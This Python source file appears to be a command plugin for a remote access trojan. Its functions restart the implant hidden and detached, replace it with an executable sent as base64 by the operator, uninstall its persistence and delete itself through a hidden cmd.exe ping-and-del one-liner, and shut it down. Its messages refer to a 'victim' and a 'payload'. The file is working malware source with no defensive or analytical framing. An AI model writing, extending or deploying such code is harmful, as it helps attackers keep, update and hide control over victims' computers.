import os, sys, time, re, base64, tempfile, threading, subprocess

NAME = "clientsettings"
_HIDE = 0x08000000
_GROUP = 0x00000200
_DETACHED = 0x00000008
_BREAKAWAY = 0x01000000
_ENV_RESTART = "ITTIHAD_RESTARTED"


def _self_path():
    if getattr(sys, "frozen", False):
        return os.path.abspath(sys.executable)
    return os.path.abspath(sys.argv[0])


def _hard_exit():
    try:
        os._exit(0)
    except Exception:
        pass


def _spawn(args, env=None):
    kwargs = dict(stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL,
                  stderr=subprocess.DEVNULL, close_fds=True)
    if env is not None:
        kwargs["env"] = env
    for flags in (_DETACHED | _GROUP | _BREAKAWAY, _DETACHED | _GROUP):
        try:
            return subprocess.Popen(args, creationflags=flags, **kwargs)
        except OSError:
            continue
    return None


def _relaunch(args, delay=0.45):
    time.sleep(delay)
    env = {k: v for k, v in os.environ.items()
           if not k.upper().startswith(("_PYI_", "_MEIPASS"))}
    env[_ENV_RESTART] = "1"
    proc = _spawn(args, env)
    if proc is None:
        return False
    time.sleep(0.25)
    _hard_exit()
    return True


def _restart_target():
    exe = _self_path()
    if getattr(sys, "frozen", False):
        return [exe]
    return [sys.executable, exe] + sys.argv[1:]


def _sanitize_name(name):
    name = os.path.basename(str(name or "").replace("\\", "/")).strip()
    name = re.sub(r"[^\w.\-]+", "_", name) or "update.exe"
    if not name.lower().endswith(".exe"):
        name += ".exe"
    return name


def _write_update(raw, name):
    current = _self_path()
    stem, ext = os.path.splitext(name)
    stamp = time.strftime("%H%M%S")
    dirs = [os.path.dirname(current), tempfile.gettempdir()]
    tried = set()
    for d in dirs:
        if not d:
            continue
        for fn in (name, f"{stem}_updated{ext}", f"{stem}_updated_{stamp}{ext}"):
            target = os.path.abspath(os.path.join(d, fn))
            key = target.lower()
            if key in tried or key == current.lower():
                continue
            tried.add(key)
            try:
                with open(target, "wb") as f:
                    f.write(raw)
                return target
            except OSError:
                continue
    return None


def restart(args=None):
    threading.Thread(target=lambda: _relaunch(_restart_target()), daemon=False).start()
    return {"ok": True, "output": "restarting payload"}


def update(args=None):
    if not args or len(args) < 2:
        return {"ok": False, "error": "usage: update <file.exe> <base64 data>"}
    name = _sanitize_name(args[0])
    try:
        raw = base64.b64decode(args[1])
    except Exception as e:
        return {"ok": False, "error": f"bad file data: {e}"}
    if len(raw) < 64 or raw[:2] != b"MZ":
        return {"ok": False, "error": "not a valid .exe file"}
    target = _write_update(raw, name)
    if not target:
        return {"ok": False, "error": "cannot write update file on victim"}
    threading.Thread(target=lambda: _relaunch([target], delay=0.55), daemon=False).start()
    return {"ok": True, "output": f"replacing payload -> {target}"}


def _remove_payload():
    time.sleep(0.45)
    try:
        from plugins import persistence
        persistence.uninstall([])
    except Exception:
        pass
    exe = _self_path()
    try:
        script = (
            f'ping -n 3 127.0.0.1 >nul & del /f /q "{exe}" & '
            f'if exist "{exe}" (ping -n 2 127.0.0.1 >nul & del /f /q "{exe}")'
        )
        subprocess.Popen(
            f"cmd.exe /c {script}",
            stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            creationflags=_HIDE | _GROUP, close_fds=True,
        )
    except Exception:
        pass
    _hard_exit()


def uninstall(args=None):
    threading.Thread(target=_remove_payload, daemon=False).start()
    return {"ok": True, "output": "removing payload from victim"}


def _close_later(delay=0.35):
    time.sleep(delay)
    _hard_exit()


def close(args=None):
    threading.Thread(target=_close_later, daemon=False).start()
    return {"ok": True, "output": "payload closed"}


COMMANDS = {
    "client_restart": restart,
    "client_update": update,
    "client_uninstall": uninstall,
    "client_close": close,
}
